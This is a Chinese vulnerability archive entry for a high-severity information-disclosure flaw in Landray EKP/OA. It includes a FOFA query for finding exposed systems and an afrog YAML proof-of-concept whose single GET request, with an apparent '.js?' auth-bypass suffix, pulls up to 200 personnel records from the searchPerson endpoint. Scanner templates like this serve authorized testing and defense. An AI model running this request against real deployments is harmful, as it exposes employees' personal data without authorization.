---
title: 'landray-syszonepersoninfo-disclosure: 蓝凌OA sysZonePersonInfo 敏感信息泄露'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EKP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-syszonepersoninfo-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/SDjHq9-JLeVPwkfMiepsag2gov2IlJ04FowTxWbiNWsUPdJELQzZU1VYraIj4jA0vpJehF7NypF2qTKLD7UkAM7GXdZGPclZuAJrop9JrBuvDW3b-7zqSMQghXUqTf6HnYxzDicFBA
references:
- https://cn-sec.com/archives/2492413.html
- https://blog.csdn.net/qq_36618918/article/details/135915527
- https://cn-sec.com/archives/2554898.html
- https://blog.csdn.net/v4w5x6/article/details/153158208
- https://www.ddpoc.com/DVB-2023-5590.html
- https://blog.csdn.net/weixin_29322553/article/details/158475860
- https://cn-sec.com/archives/2437218.html
---

# landray-syszonepersoninfo-disclosure: 蓝凌OA sysZonePersonInfo 敏感信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SDjHq9-JLeVPwkfMiepsag2gov2IlJ04FowTxWbiNWsUPdJELQzZU1VYraIj4jA0vpJehF7NypF2qTKLD7UkAM7GXdZGPclZuAJrop9JrBuvDW3b-7zqSMQghXUqTf6HnYxzDicFBA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EKP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="Landray-OA系统"

## PoC

```yaml
id: landray-syszonepersoninfo-disclosure

info:
  name: 蓝凌OA sysZonePersonInfo 敏感信息泄露
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: app="Landray-OA系统"
  reference:
    - https://mp.weixin.qq.com/s/MWq2SWS04mm7caKHK2szZA
  tags: landray,disclosure
  created: 2024/02/29

rules:
  r0:
    request:
      method: GET
      path: /sys/zone/sys_zone_personInfo/sysZonePersonInfo.do?.js?&method=searchPerson&orderby&ordertype=up&rowsize=200&s_ajax=true
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"columns":') && 
      response.body.bcontains(b'"title":') && 
      response.body.bcontains(b'"property":') && 
      response.body.bcontains(b'"currentPage":') && 
      response.body.bcontains(b'"pageSize":')
expression: r0()
```

独立文件：[`pocs/2025/2025_landray-syszonepersoninfo-disclosure-蓝凌oa-syszonepersoninfo-敏感信息泄露.yaml`](../../pocs/2025/2025_landray-syszonepersoninfo-disclosure-蓝凌oa-syszonepersoninfo-敏感信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-syszonepersoninfo-disclosure.yaml
- https://cn-sec.com/archives/2492413.html
- https://blog.csdn.net/qq_36618918/article/details/135915527
- https://cn-sec.com/archives/2554898.html
- https://blog.csdn.net/v4w5x6/article/details/153158208
- https://www.ddpoc.com/DVB-2023-5590.html
- https://blog.csdn.net/weixin_29322553/article/details/158475860
- https://cn-sec.com/archives/2437218.html
